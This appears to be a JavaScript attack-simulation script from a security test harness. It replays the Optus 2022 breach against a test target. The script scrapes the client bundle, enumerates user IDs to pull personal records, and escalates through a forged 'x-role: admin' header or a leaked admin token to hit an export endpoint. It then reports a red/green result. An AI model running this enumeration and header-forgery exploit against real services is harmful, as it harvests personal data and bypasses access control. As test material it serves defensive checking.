// Scout -> data walk -> escalation (Optus 2022 + client-only admin check).
import { BASE, j } from './_util.js';
const findings = [];
const bundle = await (await fetch(BASE + '/app.js')).text();
const promo = bundle.match(/promoCode:\s*'([^']+)'/)?.[1];
if (promo) findings.push({ agent: 'scout', kind: 'voucher_code', evidence: { source: '/app.js', value: promo } });
if (bundle.includes('/api/users/${id}')) findings.push({ agent: 'scout', kind: 'id_pattern', evidence: { route: '/api/users/:id' } });
if (bundle.includes('x-role')) findings.push({ agent: 'scout', kind: 'client_trust_header', evidence: { header: 'x-role: admin' } });

const users = [];
for (let id = 1; id <= 40; id++) { const r = await j(`/api/users/${id}`); if (r.status === 200) users.push(r.body); }
findings.push({ agent: 'data', kind: 'pii_leak', evidence: { records: users.length, fields: Object.keys(users[0] || {}) } });

const admin = users.find((u) => u.role === 'admin');
let r = await j('/api/admin/export', { headers: { 'x-role': 'admin' } });
if (r.status !== 200 && admin?.token) r = await j('/api/admin/export', { headers: { authorization: `Bearer ${admin.token}` } });
findings.push({ agent: 'escalation', kind: 'broken_access', evidence: { status: r.status, exported: r.body?.exported ?? 0 } });

console.log(JSON.stringify({ attack: 'enum-escalation', incident: 'optus-2022', expected: 0,
  observed: users.length, verdict: users.length > 1 || r.status === 200 ? 'red' : 'green', findings }));
